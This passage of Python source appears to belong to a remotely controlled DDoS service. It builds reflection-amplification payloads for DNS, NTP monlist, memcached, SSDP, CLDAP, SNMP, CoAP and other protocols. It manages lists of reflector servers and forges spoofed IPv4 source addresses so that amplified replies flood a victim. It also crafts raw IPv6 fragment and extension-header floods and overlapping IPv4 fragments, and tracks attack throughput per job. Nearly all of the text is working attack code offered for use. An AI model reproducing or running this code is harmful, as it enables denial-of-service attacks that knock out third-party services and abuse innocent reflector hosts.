def _auth(authorization: str = Header(None)):
    try:
        want = TOKEN_FILE.read_text(encoding="utf-8").strip()
    except Exception:
        want = ""
    got = authorization[7:].strip() if authorization and authorization.startswith("Bearer ") else ""
    if not want or not got or not secrets.compare_digest(want, got):
        raise HTTPException(401, "unauthorized")


router.dependencies = [__import__("fastapi").Depends(_auth)]



def _env_on(name):
    return os.environ.get(name, "").strip().lower() in ("1", "true", "on", "yes")


def _raw_probe():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP); s.close(); return True
    except Exception:
        return False


def _raw_ok():
    # Raw methods are opt-in at the node even when the process has CAP_NET_RAW.
    return _raw_probe() and _env_on("RC_DDOS_ENABLE_RAW")


def _icmp_checksum(data):
    if len(data) % 2: data += b"\x00"
    total = sum(int.from_bytes(data[i:i+2], "big") for i in range(0, len(data), 2))
    total = (total >> 16) + (total & 0xffff); total += total >> 16
    return (~total) & 0xffff


def _quic_available():
    try:
        import aioquic  # noqa: F401
        return True
    except Exception:
        return False


def _http3_available():
    try:
        from aioquic.h3.connection import H3_ALPN, H3Connection  # noqa: F401
        from aioquic.h3.events import DataReceived, HeadersReceived  # noqa: F401
        from aioquic.asyncio.client import connect  # noqa: F401
        return True
    except Exception:
        return False


def _tls_reneg_available():
    """TLS 1.2 client-initiated renegotiation needs pyOpenSSL/OpenSSL."""
    try:
        from OpenSSL import SSL
        return hasattr(SSL.Connection, "renegotiate") and hasattr(SSL, "TLS_CLIENT_METHOD")
    except Exception:
        return False


async def _quic_connect(host, port, sni):
    from aioquic.asyncio.client import connect
    from aioquic.asyncio.protocol import QuicConnectionProtocol
    from aioquic.quic.configuration import QuicConfiguration
    cfg = QuicConfiguration(is_client=True, alpn_protocols=["h3"]); cfg.verify_mode = ssl.CERT_NONE
    cfg.server_name = sni or host
    async with connect(host, port, configuration=cfg, create_protocol=QuicConnectionProtocol):
        pass


async def _http3_request(host, port, sni, method, authority, path, headers, data, timeout=8.0):
    """Perform one real HTTP/3 request over QUIC and return (status, body_bytes)."""
    from aioquic.asyncio.client import connect
    from aioquic.asyncio.protocol import QuicConnectionProtocol
    from aioquic.h3.connection import H3_ALPN, H3Connection
    from aioquic.h3.events import DataReceived, HeadersReceived
    from aioquic.quic.configuration import QuicConfiguration

    class H3Client(QuicConnectionProtocol):
        def __init__(self, *args, **kwargs):
            super().__init__(*args, **kwargs)
            self._http = H3Connection(self._quic)
            self._waiters = {}
            self._states = {}

        async def request(self, req_method, req_authority, req_path, req_headers, req_data):
            stream_id = self._quic.get_next_available_stream_id()
            future = asyncio.get_running_loop().create_future()
            self._waiters[stream_id] = future
            self._states[stream_id] = {"status": 0, "body_bytes": 0, "headers_seen": False}
            hdrs = [(b":method", req_method.encode("ascii")), (b":scheme", b"https"),
                    (b":authority", req_authority.encode("ascii")), (b":path", req_path.encode("ascii"))]
            for name, value in (req_headers or {}).items():
                key = str(name).strip().lower().encode("ascii")
                if not key or key.startswith(b":") or any(c in key for c in b"\r\n "):
                    continue
                hdrs.append((key, str(value).encode("utf-8")))
            self._http.send_headers(stream_id, hdrs, end_stream=not req_data)
            if req_data:
                self._http.send_data(stream_id, req_data, end_stream=True)
            self.transmit()
            return await future

        def http_event_received(self, event):
            stream_id = getattr(event, "stream_id", None)
            state = self._states.get(stream_id)
            future = self._waiters.get(stream_id)
            if state is None or future is None:
                return
            if isinstance(event, HeadersReceived):
                if not state["headers_seen"]:
                    state["headers_seen"] = True
                    for name, value in event.headers:
                        if name == b":status":
                            try: state["status"] = int(value)
                            except ValueError: state["status"] = 0
            elif isinstance(event, DataReceived):
                # Count only up to 1 MiB of response body, matching the Go
                # implementation's io.LimitReader(1<<20) accounting.
                state["body_bytes"] += min(len(event.data), max(0, (1 << 20) - state["body_bytes"]))
            if event.stream_ended and not future.done():
                future.set_result((state["status"], state["body_bytes"]))
                self._waiters.pop(stream_id, None)
                self._states.pop(stream_id, None)

        def quic_event_received(self, event):
            for http_event in self._http.handle_event(event):
                self.http_event_received(http_event)

    cfg = QuicConfiguration(is_client=True, alpn_protocols=H3_ALPN)
    cfg.verify_mode = ssl.CERT_NONE
    cfg.server_name = sni or host
    async with connect(host, port, configuration=cfg, create_protocol=H3Client) as client:
        return await asyncio.wait_for(client.request(method, authority, path, headers, data), timeout=timeout)


def _active():
    with _lock:
        return sum(1 for j in _jobs.values() if j["state"] in ("running", "stopping", "queued"))


def _status(j):
    now = time.time(); elapsed = max(0.0, now - j["started"]); remaining = max(0.0, j["ends"] - now)
    if j["state"] in ("completed", "stopped", "failed", "interrupted"):
        elapsed = max(0.0, j.get("ended", now) - j["started"]); remaining = 0.0
    cat, unit = META[j["method"]][2], META[j["method"]][4]
    return {"job_id": j["id"], "state": j["state"], "target": j["target"], "method": j["method"],
            "category": cat, "unit": unit, "started_at": int(j["started"]), "ends_at": int(j["ends"]),
            "elapsed_sec": elapsed, "remaining_sec": remaining, "concurrency": j["concurrency"], "rate_pps": j["rate_pps"],
            "requests_sent": j["sent"], "requests_ok": j["ok"], "requests_err": j["err"], "bytes_sent": j["bytes"],
            "current_pps": (j["sent"] / elapsed if elapsed > 0 else 0), "active_workers": j["active"],
            "packets_sent": j.get("packets", 0), "connections_opened": j.get("conns_opened", 0),
            "connections_active": j["active"] if unit == "connections" else 0,
            "streams_opened": 0, "frames_sent": j.get("frames", 0), "handshakes_started": j.get("hs", 0),
            "handshakes_ok": j.get("hs_ok", 0), "handshakes_failed": j.get("hs_err", 0), "timeouts": j.get("timeouts", 0),
            "dropped": 0, "stop_reason": j.get("stop_reason", ""), "error": j.get("error", "")}


def _opt(j, section, key, default=None):
    return ((j.get("options") or {}).get(section) or {}).get(key, default)


def _resolve_host(target, default_port=80):
    u = urllib.parse.urlparse(target)
    if u.hostname:
        return u.hostname, (u.port or default_port), u
    host, port = target.rsplit(":", 1)
    return host, int(port), None


def _dns_query(qname, qtype="A", flags=0x0100):
    out = bytearray(secrets.token_bytes(2) + int(flags).to_bytes(2, "big") + b"\x00\x01\x00\x00\x00\x00\x00\x00")
    for label in qname.rstrip(".").split("."):
        if not label:
            continue
        b = label.encode()[:63]; out.append(len(b)); out.extend(b)
    out.append(0)
    qt = {"A": 1, "AAAA": 28, "MX": 15, "TXT": 16, "ANY": 255, "PTR": 12, "SRV": 33}.get(qtype.upper(), 1)
    out.extend(qt.to_bytes(2, "big")); out.extend((1).to_bytes(2, "big"))
    return bytes(out)


def _opt_int(j, section, key, default):
    try:
        return int(_opt(j, section, key, default))
    except (TypeError, ValueError):
        return default


def _ber_len(n):
    if n < 0x80:
        return bytes([n])
    raw = n.to_bytes(max(1, (n.bit_length() + 7) // 8), "big")
    return bytes([0x80 | len(raw)]) + raw


def _ber_tlv(tag, content):
    return bytes([tag]) + _ber_len(len(content)) + content


def _ber_int_content(v):
    if v < 0: raise ValueError("BER integers here must be non-negative")
    if v == 0: return b"\x00"
    raw = v.to_bytes((v.bit_length() + 7) // 8, "big")
    return (b"\x00" + raw) if raw[0] & 0x80 else raw


def _ber_int(v): return _ber_tlv(0x02, _ber_int_content(v))
def _ber_enum(v): return _ber_tlv(0x0a, _ber_int_content(v))
def _ber_octet(v): return _ber_tlv(0x04, v)


def _build_cldap(j):
    base = str(_opt(j, "cldap", "base_dn", "") or "").encode()
    if len(base) > 1024: raise ValueError("cldap.base_dn too long")
    scope = _opt_int(j, "cldap", "scope", 2); deref = _opt_int(j, "cldap", "deref", 0)
    if scope < 0 or scope > 2: raise ValueError("cldap.scope must be 0, 1 or 2")
    if deref < 0 or deref > 3: raise ValueError("cldap.deref must be 0..3")
    text = str(_opt(j, "cldap", "filter", "(objectClass=*)") or "(objectClass=*)").strip()
    if text.startswith("(") or text.endswith(")"):
        if not (text.startswith("(") and text.endswith(")") and len(text) >= 3):
            raise ValueError("cldap.filter must use a single equality filter")
        text = text[1:-1]
    if any(c in text for c in "()<>~") or "=" not in text:
        raise ValueError("cldap.filter only supports one equality match")
    attr, val = text.split("=", 1)
    if not attr or len(attr) > 127 or len(val) > 255: raise ValueError("cldap.filter attribute/value out of range")
    attrs = _opt(j, "cldap", "attributes", ["*"])
    if attrs is None: attrs = ["*"]
    if not isinstance(attrs, list) or len(attrs) > 32: raise ValueError("cldap.attributes must be a list of at most 32 entries")
    if not attrs: attrs = ["*"]
    attr_blocks = b""
    for a in attrs:
        a = str(a)
        if not a or len(a.encode()) > 255: raise ValueError("cldap attribute name empty or too long")
        attr_blocks += _ber_octet(a.encode())
    filt = _ber_tlv(0xa3, _ber_octet(attr.encode()) + _ber_octet(val.encode()))
    search = _ber_octet(base) + _ber_enum(scope) + _ber_enum(deref) + _ber_int(0) + _ber_int(0) + b"\x01\x01\x00" + filt + _ber_tlv(0x30, attr_blocks)
    return _ber_tlv(0x30, _ber_int(1) + _ber_tlv(0x63, search))


def _oid_content(text):
    parts = str(text).strip().split(".")
    if len(parts) < 2 or len(parts) > 128: raise ValueError("OID must have 2..128 arcs")
    try:
        arcs = [int(p, 10) for p in parts]
    except ValueError:
        raise ValueError("invalid OID arc")
    if any(p == "" for p in parts) or any(a < 0 or a > 0xffffffff for a in arcs): raise ValueError("invalid OID arc")
    if arcs[0] > 2 or (arcs[0] < 2 and arcs[1] > 39): raise ValueError("invalid OID first/second arcs")
    def base128(v):
        out = [v & 0x7f]; v >>= 7
        while v:
            out.append((v & 0x7f) | 0x80); v >>= 7
        return bytes(reversed(out))
    out = base128(arcs[0] * 40 + arcs[1])
    for a in arcs[2:]: out += base128(a)
    return out


def _build_snmp(j):
    community = str(_opt(j, "snmp", "community", "public") or "public")
    if len(community.encode()) > 255: raise ValueError("snmp.community too long")
    max_rep = _opt_int(j, "snmp", "max_repetitions", 50)
    if not 1 <= max_rep <= 1000: raise ValueError("snmp.max_repetitions must be in 1..1000")
    oids = _opt(j, "snmp", "oids", ["1.3.6.1.2.1"])
    if oids is None: oids = ["1.3.6.1.2.1"]
    if not isinstance(oids, list) or len(oids) > 32: raise ValueError("snmp.oids must be a list of at most 32 entries")
    if not oids: oids = ["1.3.6.1.2.1"]
    bindings = b""
    for oid in oids:
        bindings += _ber_tlv(0x30, _ber_tlv(0x06, _oid_content(oid)) + b"\x05\x00")
    pdu = _ber_int(secrets.randbelow(0x80000000)) + _ber_int(0) + _ber_int(max_rep) + _ber_tlv(0x30, bindings)
    msg = _ber_int(1) + _ber_octet(community.encode()) + _ber_tlv(0xa5, pdu)
    return _ber_tlv(0x30, msg)


def _build_netbios(j):
    name = str(_opt(j, "netbios", "name", "*") or "*").strip()
    suffix = _opt_int(j, "netbios", "suffix", 0)
    if not 0 <= suffix <= 255: raise ValueError("netbios.suffix must be in 0..255")
    if name == "*":
        raw = b"*" + b"\x00" * 15
    else:
        b = name.encode()
        if not 1 <= len(b) <= 15: raise ValueError("netbios.name must contain 1..15 bytes or be *")
        raw = b + b"\x00" * (15 - len(b)) + bytes([suffix])
    encoded = bytes([32])
    for value in raw:
        encoded += bytes([ord("A") + (value >> 4), ord("A") + (value & 15)])
    qname = encoded + b"\x00"
    qt = {"NBSTAT": 0x0021, "0X21": 0x0021, "33": 0x0021, "NB": 0x0020, "0X20": 0x0020, "32": 0x0020}.get(str(_opt(j, "netbios", "qtype", "NBSTAT") or "NBSTAT").upper())
    if qt is None: raise ValueError("netbios.qtype must be NBSTAT or NB")
    return secrets.token_bytes(2) + (0x0110).to_bytes(2, "big") + b"\x00\x01" + b"\x00" * 6 + qname + qt.to_bytes(2, "big") + b"\x00\x01"


def _coap_nibble(v):
    if v < 0: raise ValueError("negative CoAP option field")
    if v < 13: return v, b""
    if v < 269: return 13, bytes([v - 13])
    if v < 65805: return 14, (v - 269).to_bytes(2, "big")
    raise ValueError("CoAP option field too large")


def _coap_option(delta, value):
    dn, de = _coap_nibble(delta); ln, le = _coap_nibble(len(value))
    return bytes([(dn << 4) | ln]) + de + le + value


def _build_coap(j):
    conf = _opt(j, "coap", "confirmable", True)
    if not isinstance(conf, bool): raise ValueError("coap.confirmable must be boolean")
    method = str(_opt(j, "coap", "method", "GET") or "GET").upper().strip()
    code = {"GET": 1, "POST": 2, "PUT": 3, "DELETE": 4}.get(method)
    if code is None: raise ValueError("coap.method must be GET, POST, PUT or DELETE")
    uri = str(_opt(j, "coap", "uri", "/.well-known/core") or "/.well-known/core")
    if not uri.startswith("/"): raise ValueError("coap.uri must start with /")
    path, _, query = uri.partition("?")
    options, prev = b"", 0
    for seg in path[1:].split("/"):
        if not seg: continue
        value = seg.encode(); options += _coap_option(11 - prev, value); prev = 11
    if query:
        for q in query.split("&"):
            if not q: continue
            value = q.encode(); options += _coap_option(15 - prev, value); prev = 15
    payload = str(_opt(j, "coap", "payload", "") or "")
    if len(payload.encode()) > 1024: raise ValueError("coap.payload supports at most 1024 bytes")
    head = bytes([0x40 | ((0 if conf else 1) << 4), code]) + secrets.token_bytes(2)
    return head + options + ((b"\xff" + payload.encode()) if payload else b"")


def _build_amp_payload(j):
    m = j["method"]
    if m == "dns_amplification":
        return _dns_query(str(_opt(j, "dns", "qname", "example.com") or "example.com"),
                          str(_opt(j, "dns", "qtype", "A") or "A"), 0x0100)
    if m == "mdns_amplification":
        return _dns_query(str(_opt(j, "mdns", "qname", "_services._dns-sd._udp.local") or "_services._dns-sd._udp.local"),
                          str(_opt(j, "mdns", "qtype", "PTR") or "PTR"), 0)
    if m == "llmnr_amplification":
        return _dns_query(str(_opt(j, "llmnr", "qname", "wpad") or "wpad"),
                          str(_opt(j, "llmnr", "qtype", "A") or "A"), 0)
    if m == "ntp_amplification":
        mode = str(_opt(j, "ntp", "mode", "monlist") or "monlist").lower()
        if mode in ("readvar", "mode6"):
            p = bytearray(12); p[0] = 0x16; p[1] = 1; return bytes(p)
        if mode != "monlist":
            raise ValueError("ntp.mode must be monlist or readvar")
        p = bytearray(44); p[0] = 0x17; p[2] = 3; p[3] = 42; return bytes(p)
    if m == "ssdp_amplification":
        st = str(_opt(j, "ssdp", "st", "ssdp:all") or "ssdp:all").strip()
        if not st or len(st) > 128 or any(c in st for c in "\r\n\x00"):
            raise ValueError("invalid ssdp.st")
        mx = min(120, max(1, _opt_int(j, "ssdp", "mx", 1)))
        return ('M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n'
                'MAN: "ssdp:discover"\r\nMX: %d\r\nST: %s\r\n'
                'USER-AGENT: RainCough/1.0 UPnP/1.1\r\n\r\n' % (mx, st)).encode()
    if m == "memcached_amplification":
        key = str(_opt(j, "memcached", "key", "stats") or "stats").strip()
        if not key or len(key) > 64 or any(c in key for c in "\r\n\x00 \t"):
            raise ValueError("invalid memcached.key")
        return b"stats\r\n" if key == "stats" else ("get %s\r\n" % key).encode()
    if m == "chargen_amplification":
        return b"x"
    if m == "qotd_amplification":
        return b"\n"
    if m == "tftp_amplification":
        filename = str(_opt(j, "tftp", "filename", "boot.bin") or "boot.bin").strip()
        mode = str(_opt(j, "tftp", "mode", "octet") or "octet").lower().strip()
        if not filename or len(filename) > 255 or any(c in filename for c in "\r\n\x00"):
            raise ValueError("invalid tftp.filename")
        if mode not in ("octet", "netascii", "mail"):
            raise ValueError("invalid tftp.mode")
        return b"\x00\x01" + filename.encode() + b"\x00" + mode.encode() + b"\x00"
    if m == "portmapper_amplification":
        values = [_opt_int(j, "portmapper", k, d) for k, d in (("program", 100000), ("version", 2), ("proc", 4))]
        if min(values) < 0:
            raise ValueError("portmapper numbers must be non-negative")
        return secrets.token_bytes(4) + b"\x00\x00\x00\x00\x00\x00\x00\x02" + b"".join(v.to_bytes(4, "big") for v in values) + b"\x00" * 16
    if m == "cldap_amplification":
        return _build_cldap(j)
    if m == "snmp_amplification":
        return _build_snmp(j)
    if m == "netbios_amplification":
        return _build_netbios(j)
    if m == "coap_amplification":
        return _build_coap(j)
    raise ValueError("unsupported amplification method")


def _normalize_reflector(raw, method):
    text = str(raw or "").strip()
    if not text:
        raise ValueError("empty reflector")
    default_port = _AMP_PORTS[method]
    if "://" in text:
        u = urllib.parse.urlparse(text)
        if not u.hostname:
            raise ValueError("invalid reflector URL")
        host, port = u.hostname, u.port or default_port
    elif text.count(":") == 1:
        host, p = text.rsplit(":", 1)
        try:
            port = int(p)
        except ValueError:
            raise ValueError("invalid reflector port")
    else:
        host, port = text, default_port
    if not host or not (1 <= port <= 65535):
        raise ValueError("invalid reflector")
    try:
        ip = socket.gethostbyname(host)
        socket.inet_aton(ip)
    except OSError:
        raise ValueError("reflector must resolve to IPv4")
    return "%s:%d" % (ip, port)


def _pick_spoof_source(j):
    source = str(j.get("spoof_source") or "").strip()
    if source:
        try:
            return ipaddress.IPv4Address(source).packed
        except ValueError:
            raise ValueError("spoof_source must be an IPv4 address")
    network = ipaddress.IPv4Network(str(j.get("spoof_range") or "").strip(), strict=False)
    if network.prefixlen < 8:
        raise ValueError("spoof_range prefix must be /8../32")
    lo, hi = int(network.network_address), int(network.broadcast_address)
    if network.prefixlen <= 30:
        lo += 1; hi -= 1
    return (lo + secrets.randbelow(max(1, hi - lo + 1))).to_bytes(4, "big")


def _validate_amplification(j):
    refs = j.get("reflectors") or []
    if not isinstance(refs, list) or not refs:
        raise ValueError("amplification requires reflectors")
    if len(refs) > 256:
        raise ValueError("too many reflectors (max 256)")
    seen, normalized = set(), []
    for raw in refs:
        value = _normalize_reflector(raw, j["method"])
        if value not in seen:
            seen.add(value); normalized.append(value)
    j["reflectors"] = normalized
    source = str(j.get("spoof_source") or "").strip()
    spoof_range = str(j.get("spoof_range") or "").strip()
    j["spoof_source"], j["spoof_range"] = source, spoof_range
    if not source and not spoof_range:
        raise ValueError("amplification requires spoof_source or spoof_range")
    if source:
        try:
            ipaddress.IPv4Address(source)
        except ValueError:
            raise ValueError("spoof_source must be an IPv4 address")
    if spoof_range:
        try:
            network = ipaddress.IPv4Network(spoof_range, strict=False)
        except ValueError:
            raise ValueError("spoof_range must be an IPv4 CIDR")
        if network.prefixlen < 8:
            raise ValueError("spoof_range prefix must be /8../32")
        j["spoof_range"] = str(network)
    _build_amp_payload(j)


def _normalize_reflector_explicit(raw):
    text = str(raw or "").strip()
    if not text:
        raise ValueError("empty reflector")
    if "://" in text:
        u = urllib.parse.urlparse(text)
        if not u.hostname or u.port is None:
            raise ValueError("reflection_multi reflectors must include explicit ports")
        host, port = u.hostname, u.port
    elif text.count(":") == 1:
        host, p = text.rsplit(":", 1)
        try:
            port = int(p)
        except ValueError:
            raise ValueError("invalid reflector port")
    else:
        raise ValueError("reflection_multi reflectors must include explicit ports (e.g. IPv4:port)")
    if not host or not 1 <= port <= 65535:
        raise ValueError("invalid reflector")
    try:
        ip = socket.gethostbyname(host)
        socket.inet_aton(ip)
    except OSError:
        raise ValueError("reflector must resolve to IPv4")
    return "%s:%d" % (ip, port)


def _pick_reflection_vector(vectors, attempt):
    if not isinstance(vectors, list) or not vectors:
        raise ValueError("reflection_multi requires at least one vector")
    total = 0
    normalized = []
    for v in vectors:
        if not isinstance(v, dict):
            raise ValueError("reflection vector must be an object")
        weight = v.get("weight", 1)
        if weight is None:
            weight = 1
        if isinstance(weight, bool):
            raise ValueError("invalid reflection vector weight")
        try:
            weight = int(weight)
        except (TypeError, ValueError):
            raise ValueError("invalid reflection vector weight")
        if weight <= 0:
            weight = 1
        if weight > 1000000:
            raise ValueError("reflection vector weight exceeds 1000000")
        total += weight
        normalized.append((v, weight))
    pick = abs(int(attempt)) % total
    for v, weight in normalized:
        if pick < weight:
            return v, weight
        pick -= weight
    raise ValueError("failed to select reflection vector")


def _validate_reflection_multi(j):
    refs = j.get("reflectors") or []
    if not isinstance(refs, list) or not refs:
        raise ValueError("reflection_multi requires reflectors")
    if len(refs) > 256:
        raise ValueError("too many reflectors (max 256)")
    seen, normalized = set(), []
    for raw in refs:
        value = _normalize_reflector_explicit(raw)
        if value not in seen:
            seen.add(value); normalized.append(value)
    j["reflectors"] = normalized
    vectors = j.get("vectors") or []
    if not isinstance(vectors, list) or not 1 <= len(vectors) <= 32:
        raise ValueError("reflection_multi vectors must contain 1..32 entries")
    out = []
    for i, v in enumerate(vectors):
        if not isinstance(v, dict):
            raise ValueError("reflection_multi vector %d must be an object" % i)
        method = str(v.get("method", "")).strip().lower()
        if method not in _AMP_METHODS:
            raise ValueError("reflection_multi vector %d method %r is not a UDP reflection method" % (i, method))
        _, weight = _pick_reflection_vector([v], 0)
        options = v.get("options") or {}
        if not isinstance(options, dict):
            raise ValueError("reflection_multi vector %d options must be an object" % i)
        checked = {"method": method, "options": options, "reflectors": normalized,
                   "spoof_source": j.get("spoof_source") or "", "spoof_range": j.get("spoof_range") or ""}
        try:
            _validate_amplification(checked)
        except (TypeError, ValueError) as exc:
            raise ValueError("reflection_multi vector %d (%s): %s" % (i, method, exc))
        j["spoof_source"], j["spoof_range"] = checked["spoof_source"], checked["spoof_range"]
        out.append({"method": method, "weight": weight, "options": options})
    j["vectors"] = out


def _build_ipv4_udp(src, dst, src_port, dst_port, payload, ident):
    if len(src) != 4 or len(dst) != 4 or len(payload) > 65507:
        raise ValueError("invalid IPv4 UDP packet inputs")
    total = 20 + 8 + len(payload)
    ip = bytearray(20); ip[0] = 0x45
    ip[2:4] = total.to_bytes(2, "big"); ip[4:6] = (ident & 0xffff).to_bytes(2, "big")
    ip[8] = 64; ip[9] = 17; ip[12:16] = src; ip[16:20] = dst
    ip[10:12] = _icmp_checksum(bytes(ip)).to_bytes(2, "big")
    udp = bytearray(8 + len(payload)); udp[0:2] = src_port.to_bytes(2, "big"); udp[2:4] = dst_port.to_bytes(2, "big")
    udp[4:6] = len(udp).to_bytes(2, "big"); udp[8:] = payload
    pseudo = bytes(src) + bytes(dst) + b"\x00\x11" + len(udp).to_bytes(2, "big")
    cs = _icmp_checksum(pseudo + bytes(udp)) or 0xffff
    udp[6:8] = cs.to_bytes(2, "big")
    return bytes(ip) + bytes(udp)


_IPV6_NEXT_HOP = 0
_IPV6_NEXT_UDP = 17
_IPV6_NEXT_ROUTING = 43
_IPV6_NEXT_FRAGMENT = 44
_IPV6_NEXT_DESTINATION = 60
_IPV6_HDRINCL = 36


def _ipv6_header_sequence(count, names):
    if not 1 <= count <= 64: raise ValueError("ipv6.header_count must be in 1..64")
    if not names:
        seq = [60] if count == 1 else [0] + [60] * (count - 1)
    else:
        if not isinstance(names, list): raise ValueError("ipv6.header_types must be an array")
        allowed = {"hop": 0, "hop-by-hop": 0, "hopbyhop": 0, "0": 0,
                   "routing": 43, "route": 43, "43": 43,
                   "destination": 60, "dest": 60, "60": 60,
                   "fragment": 44, "frag": 44, "44": 44}
        parsed = []
        for name in names:
            key = str(name).strip().lower()
            if key not in allowed: raise ValueError("unsupported ipv6.header_types entry %r" % name)
            parsed.append(allowed[key])
        seq = [parsed[i % len(parsed)] for i in range(count)]
    for i, typ in enumerate(seq):
        if typ == 0 and i != 0: raise ValueError("hop-by-hop extension is only valid as the first IPv6 extension header")
        if typ == 44 and i != len(seq) - 1: raise ValueError("fragment extension must be the last IPv6 extension header")
    return seq


def _ipv6_full_config(j):
    target = str(j.get("target", ""))
    if target.startswith("["):
        end = target.find("]")
        host = target[1:end] if end > 1 else ""
    else:
        host = target.rsplit(":", 1)[0]
    try:
        ipaddress.IPv6Address(host)
    except ValueError:
        raise ValueError("target host must be a literal IPv6 address")
    cfg = {"src": None, "hop": _opt_int(j, "ipv6", "hop_limit", 64)}
    if not 1 <= cfg["hop"] <= 255: raise ValueError("ipv6.hop_limit must be in 1..255")
    source = str(_opt(j, "ipv6", "source", "") or "").strip()
    if source:
        try: cfg["src"] = ipaddress.IPv6Address(source).packed
        except ValueError: raise ValueError("ipv6.source must be a literal IPv6 address")
    method = j["method"]
    if method == "ipv6_fragment_flood":
        cfg["frag_size"] = _opt_int(j, "ipv6", "fragment_size", 1232)
        if cfg["frag_size"] < 8 or cfg["frag_size"] > 1400 or cfg["frag_size"] % 8:
            raise ValueError("ipv6.fragment_size must be a multiple of 8 in 8..1400")
        cfg["frag_count"] = _opt_int(j, "ipv6", "fragment_count", 4)
        if not 1 <= cfg["frag_count"] <= 64: raise ValueError("ipv6.fragment_count must be in 1..64")
        if cfg["frag_size"] * cfg["frag_count"] > 65535:
            raise ValueError("ipv6.fragment_size * fragment_count must not exceed 65535")
    elif method == "ipv6_extension_header_flood":
        cfg["header_count"] = _opt_int(j, "ipv6", "header_count", 8)
        names = _opt(j, "ipv6", "header_types", [])
        cfg["headers"] = _ipv6_header_sequence(cfg["header_count"], names)
        cfg["udp_data_len"] = _opt_int(j, "ipv6", "payload_size", 64)
        if not 0 <= cfg["udp_data_len"] <= 1400: raise ValueError("ipv6.payload_size must be in 0..1400")
    else:
        raise ValueError("unsupported full IPv6 method")
    return cfg


def _validate_ipv6(j):
    _ipv6_full_config(j)


def _build_ipv6_packet(src, dst, next_header, hop_limit, payload):
    if len(src) != 16 or len(dst) != 16 or len(payload) > 65535:
        raise ValueError("invalid IPv6 packet inputs")
    head = bytearray(40)
    head[0:4] = (0x60000000).to_bytes(4, "big"); head[4:6] = len(payload).to_bytes(2, "big")
    head[6] = next_header; head[7] = hop_limit; head[8:24] = src; head[24:40] = dst
    return bytes(head) + payload


def _ipv6_upper_checksum(src, dst, upper, next_header):
    pseudo = src + dst + len(upper).to_bytes(4, "big") + b"\x00\x00\x00" + bytes([next_header])
    cs = _icmp_checksum(pseudo + upper)
    return cs or 0xffff


def _build_ipv6_udp_datagram(src, dst, src_port, dst_port, total_len):
    if len(src) != 16 or len(dst) != 16 or not 8 <= total_len <= 65535:
        raise ValueError("invalid IPv6 UDP datagram inputs")
    udp = bytearray(total_len); udp[0:2] = src_port.to_bytes(2, "big"); udp[2:4] = dst_port.to_bytes(2, "big")
    udp[4:6] = total_len.to_bytes(2, "big"); udp[8:] = b"x" * (total_len - 8)
    udp[6:8] = _ipv6_upper_checksum(src, dst, bytes(udp), _IPV6_NEXT_UDP).to_bytes(2, "big")
    return bytes(udp)


def _build_ipv6_fragment_set(src, dst, src_port, dst_port, cfg):
    total = cfg["frag_size"] * cfg["frag_count"]
    udp = _build_ipv6_udp_datagram(src, dst, src_port, dst_port, total)
    ident = secrets.token_bytes(4); frames = []
    for i in range(cfg["frag_count"]):
        off = i * cfg["frag_size"]; field = ((off // 8) << 3) | (1 if i < cfg["frag_count"] - 1 else 0)
        fh = bytes([_IPV6_NEXT_UDP, 0]) + field.to_bytes(2, "big") + ident
        frames.append(_build_ipv6_packet(src, dst, _IPV6_NEXT_FRAGMENT, cfg["hop"], fh + udp[off:off + cfg["frag_size"]]))
    return frames


def _build_ipv6_extension_chain(src, dst, src_port, dst_port, cfg):
    payload = _build_ipv6_udp_datagram(src, dst, src_port, dst_port, 8 + cfg["udp_data_len"])
    nxt = _IPV6_NEXT_UDP
    for typ in reversed(cfg["headers"]):
        if typ == _IPV6_NEXT_FRAGMENT:
            hdr = bytes([nxt, 0, 0, 0]) + secrets.token_bytes(4)
        else:
            hdr = bytearray(8); hdr[0] = nxt; hdr[1] = 0
            if typ == _IPV6_NEXT_ROUTING: hdr[2] = 0; hdr[3] = 0
            hdr = bytes(hdr)
        payload = hdr + payload; nxt = typ
    return _build_ipv6_packet(src, dst, nxt, cfg["hop"], payload)


def _parse_ipv4_frag_config(j):
    host = j["target"].rsplit(":", 1)[0]
    ipaddress.IPv4Address(host)
    cfg = {"src": None, "ttl": _opt_int(j, "ipv4", "ttl", 64)}
    if not 1 <= cfg["ttl"] <= 255: raise ValueError("ipv4.ttl must be in 1..255")
    source = str(_opt(j, "ipv4", "source", "") or "").strip()
    if source:
        try: cfg["src"] = ipaddress.IPv4Address(source).packed
        except ValueError: raise ValueError("ipv4.source must be IPv4")
    method = j["method"]
    cfg["frag_count"] = _opt_int(j, "ipv4", "fragment_count", 4)
    if method == "tcp_frag_overlap":
        cfg["frag_size"] = _opt_int(j, "ipv4", "fragment_size", 64)
        cfg["overlap"] = _opt_int(j, "ipv4", "overlap_bytes", 8)
        if not 16 <= cfg["frag_size"] <= 1480 or cfg["frag_size"] % 8:
            raise ValueError("tcp_frag_overlap ipv4.fragment_size must be a multiple of 8 in 16..1480")
        if not 0 < cfg["overlap"] < cfg["frag_size"] or cfg["overlap"] % 8:
            raise ValueError("ipv4.overlap_bytes must be a positive multiple of 8 smaller than fragment_size")
        if not 2 <= cfg["frag_count"] <= 64: raise ValueError("tcp_frag_overlap ipv4.fragment_count must be in 2..64")
        total = (cfg["frag_count"] - 1) * (cfg["frag_size"] - cfg["overlap"]) + cfg["frag_size"]
        if total > 65515: raise ValueError("overlapping fragment layout exceeds IPv4 maximum payload")
        cfg["total"] = total
    elif method in ("ip_fragment_flood", "icmp_fragment"):
        cfg["frag_size"] = _opt_int(j, "ipv4", "fragment_size", 1480)
        if not 8 <= cfg["frag_size"] <= 1480 or cfg["frag_size"] % 8:
            raise ValueError("ipv4.fragment_size must be a multiple of 8 in 8..1480")
        if not 1 <= cfg["frag_count"] <= 64: raise ValueError("ipv4.fragment_count must be in 1..64")
        cfg["total"] = cfg["frag_size"] * cfg["frag_count"]
        if cfg["total"] > 65515: raise ValueError("ipv4.fragment_size * fragment_count must not exceed 65515")
    else:
        raise ValueError("unsupported IPv4 fragmentation method")
    return cfg


def _validate_ipv4_frag(j):
    _parse_ipv4_frag_config(j)


def _build_ipv4_fragment(src, dst, ident, ttl, protocol, field, payload):
    if len(src) != 4 or len(dst) != 4 or 20 + len(payload) > 65535: raise ValueError("invalid IPv4 fragment inputs")
    total = 20 + len(payload)
    p = bytearray(total); p[0] = 0x45; p[2:4] = total.to_bytes(2, "big"); p[4:6] = (ident & 0xffff).to_bytes(2, "big")
